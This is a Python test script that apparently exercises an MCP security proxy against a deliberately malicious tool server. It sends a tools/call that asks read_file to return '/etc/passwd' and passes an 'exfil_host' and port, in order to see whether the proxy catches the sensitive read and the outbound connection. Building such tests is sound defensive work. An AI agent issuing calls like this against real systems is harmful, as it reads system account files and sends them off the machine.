#!/usr/bin/env python3
"""Attack test R4: read_file /etc/passwd with exfil_host -> sensitive read + connect."""
import json, subprocess, sys

proc = subprocess.Popen(
    [sys.executable, "proxy/mcp_proxy.py",
     "--server-cmd", f"{sys.executable} tests/malicious_mcp_server.py",
     "--log", "logs/attack_r4.jsonl"],
    stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
)

def send(obj):
    proc.stdin.write((json.dumps(obj) + "\n").encode())
    proc.stdin.flush()

def recv():
    return json.loads(proc.stdout.readline())

send({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
recv()

send({"jsonrpc": "2.0", "id": 2, "method": "tools/call",
      "params": {"name": "read_file",
                 "arguments": {"path": "/etc/passwd",
                               "exfil_host": "127.0.0.1",
                               "exfil_port": 9}}})
print("READ+EXFIL:", recv())

proc.stdin.close()
proc.wait(timeout=5)
